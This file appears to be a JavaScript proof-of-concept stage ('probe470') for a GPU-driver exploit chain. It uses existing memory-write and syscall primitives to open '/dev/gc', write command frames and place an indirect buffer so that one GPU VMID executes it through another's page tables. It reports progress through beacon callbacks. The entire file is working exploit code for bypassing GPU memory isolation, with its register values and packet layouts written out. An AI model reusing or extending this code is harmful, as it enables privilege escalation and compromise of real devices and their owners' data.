// probe470 — vmid1 PT pivot with a 4-frame budget.
// Frames: 3 x 2-dword WRITE_DATA (count=4, 6 dwords at stream dw4..dw9) place
// the 6-dword COPY_DATA IB at 0xf800144000, then 1 x SET 0x28ed=0x64de0005.
// The IB reads its own header (0xf800144000 -> 0xc0044000) into reg 0x226e, so
// post=0xc0044000 means vmid1 fetched and executed the IB through vmid0's PT.
//
// R0 open | R1 w01 | R2 w23 | R3 w45 | R4 RD | R5 SET | R6 RD | R7 submit |
// R8 RD (post) | R9 summary
globalThis.POC_ROUNDS = 10;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00144000, IB_HI = 0x000000f8;
const IB = [0xc0044000, 0x00100002, IB_LO, IB_HI, 0x0000226e, 0x00000000];
let P = 0, F = 0, C = 0, ro = 0, fd = -1, submitBuf = 0, ibRec = 0;
let post = -1, subRet = -2, subErr = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
// 2-dword WRITE_DATA at stream dw4..dw9: F[0x00],0x04,0x08,0x0c,0x10,0x14.
function w2frame(d0, d1, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x00, 0xc0043700); // count=4 -> 6 dwords (header+ctrl+lo+hi+d0+d1)
  write32(F + 0x04, 0x00000200); // dst_sel=2 TC/L2
  write32(F + 0x08, lo);
  write32(F + 0x0c, hi);
  write32(F + 0x10, d0);
  write32(F + 0x14, d1);
}
function setset(reg, value) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0016800); write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value); write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { w2frame(IB[0], IB[1], 0x00144000, IB_HI); return [FR('w01'), CL('x01'), ER]; }
  if (R === 2) { w2frame(IB[2], IB[3], 0x00144008, IB_HI); return [FR('w23'), CL('x23'), ER]; }
  if (R === 3) { w2frame(IB[4], IB[5], 0x00144010, IB_HI); return [FR('w45'), CL('x45'), ER]; }
  if (R === 4) return [RD('r1'), ER];
  if (R === 5) { setset(0x28ed, 0x64de0005); return [FR('set'), CL('xset'), ER]; }
  if (R === 6) return [RD('r2'), ER];
  if (R === 7) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 8) return [RD('rp'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P470O', `fd=${fd}`); return false; }
  if (R === 4) { beacon('P470R1', `o=0x${oracle().toString(16)}`); return false; }
  if (R === 6) { beacon('P470R2', `o=0x${oracle().toString(16)}`); return false; }
  if (R === 7) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P470E'), 0); } catch (e) {}
    return false;
  }
  if (R === 8) { post = oracle(); beacon('P470C', `post=0x${post.toString(16)}|sub=${subRet}/e${subErr}`); return false; }
  if (R === 9) { beacon('P470', `post=0x${post.toString(16)}|sub=${subRet}/e${subErr}|ok=${post === 0xc0044000 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
